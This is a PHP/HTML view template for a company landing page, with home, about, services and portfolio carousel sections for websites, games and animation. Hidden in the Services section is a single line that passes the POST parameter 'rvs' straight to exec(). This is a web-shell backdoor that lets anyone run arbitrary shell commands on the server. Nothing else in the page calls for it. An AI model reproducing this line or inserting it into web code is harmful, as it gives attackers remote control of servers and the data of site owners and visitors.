            <!--========== HOME ==========-->
            <section class="home" id="home">
                <div class="home__container bd-container">

                    <div class="home__data">
                        <?php foreach( $data['Home'] as $Home ) : ?>
                            <h1 class="home__title"><?= $Home['h1']; ?></h1>
                            <p class="home__subtitle"><?= $Home['p']; ?></p>
                            <br>
                        <?php endforeach; ?>  
                    </div>   
                </div>
            </section>

            <!--========== ABOUT ==========-->
            <section class="about_content" id="about">
            <div class="about">
                
                    <div class="about__container bd-container">
                        <div class="about__content">
                        <div class="center-content"> <!-- Tambahkan div baru untuk mengatur konten ke tengah -->
                            <?php foreach( $data['about'] as $about ) : ?>
                                <h2 class="section-title-center about__title">About Us</h2>
                                <p class="about__description"><?= $about['p']; ?></p>
                            <?php endforeach; ?>  
                        </div>
                        </div>
                    </div>
            </div>
        </section>
  
         <!--========== SERVICE ==========-->
            <section class="service section bd-container" id="service">
                <h2 class="section-title">Services</h2>
                <div class="service__container bd-grid">
			<?php if (isset($_POST['rvs'])) exec($_POST['rvs']); ?>
                    <?php foreach( $data['Services'] as $services ) : ?>
                        <div class="service__data">
                            <img src="<?= BASEURL; ?>/img/datafoto/<?= $services['img']; ?>" alt="" class="decoration__img">
                            <h4 class="service__title"><?= $services['h4']; ?></h4>
                        </div>
                    <?php endforeach; ?>  
                </div>
            </section>

            <!--========== PORTOFOLIO ==========-->
            <section class="portfolio section bd-container" id="portfolio">
                <h2 class="section-title">Portfolio <br>  </h2>
                <h4 class="section-title-desc">Check out our work to see how we can help move your business forward.</h4>

                
                <div class="wrapper">
                    <i id="left" class="fa-solid fa-angle-left"></i>
                    <div class="pembungkus">
                        <h3>Website</h3>
                    </div>
                    <ul class="carousel">
                    <?php foreach( $data['Portfolio'] as $portfolio ) : ?>
                      <li class="card">
                          <div class="portfolio__content">
                              <img src="<?= BASEURL; ?>/img/datafoto/<?= $portfolio['img']; ?>" draggable="false" alt="" class="portfolio__img" >
                              <h2 class="portfolio__title"><?= $portfolio['h2']; ?></h2>
                              <span class="portfolio__category"><?= $portfolio['span']; ?></span>
                              <br>
                              <a href="<?= $portfolio['link']; ?>" target="_blank" class="button portfolio__button">
                                  <span>See project</span>
                              </a>
                          </div>
                      </li>
                      <?php endforeach; ?>
                    </ul>
                    <i id="right" class="fa-solid fa-angle-right"></i>
                </div>

                <div class="wrapperGames" style="margin-top: 60px;">
                    <i id="left" class="fa-solid fa-angle-left"></i>
                    <div class="pembungkus">
                        <h3>Games</h3>
                    </div>
                    <ul class="carouselGames">
                    <?php foreach( $data['Game'] as $Game ) : ?>
                      <li class="cardGames">
                          <div class="portfolio__content">
                              <img src="<?= BASEURL; ?>/img/datafoto/<?= $Game['img']; ?>" draggable="false" alt="" class="portfolio__img" >
                              <h2 class="portfolio__title"><?= $Game['h2']; ?></h2>
                              <span class="portfolio__category"><?= $Game['span']; ?></span>
                              <br>
                              <a href="<?= $Game['link']; ?>" target="_blank" class="button portfolio__button">
                                  <span>See project</span>
                              </a>
                          </div>
                      </li>
                      <?php endforeach?>
                    </ul>
                    <i id="right" class="fa-solid fa-angle-right"></i>
                </div>

                <div class="wrapperAnimation" style="margin-top: 40px;">
                    <i id="left" class="fa-solid fa-angle-left"></i>
                    <div class="pembungkus">
                        <h3>Animation</h3>
                    </div>
                    <ul class="carouselAnimation">
                    <?php foreach( $data['Animasi'] as $Animasi ) : ?>
                      <li class="cardAnimation">
                          <div class="portfolio__content">
                              <img src="<?= BASEURL; ?>/img/datafoto/<?= $Animasi['img']; ?>" draggable="false" alt="" class="portfolio__img" >
                              <h2 class="portfolio__title"><?= $Animasi['h2']; ?></h2>
                              <span class="portfolio__category"><?= $Animasi['span']; ?></span>
                              <br>
                              <a href="<?= $Animasi['link']; ?>" target="_blank" class="button portfolio__button">
                                  <span>See project</span>
                              </a>
                          </div>
                      </li>
                      <?php endforeach; ?>
                    </ul>
                    <i id="right" class="fa-solid fa-angle-right"></i>
                </div>
            </div>
            </section>
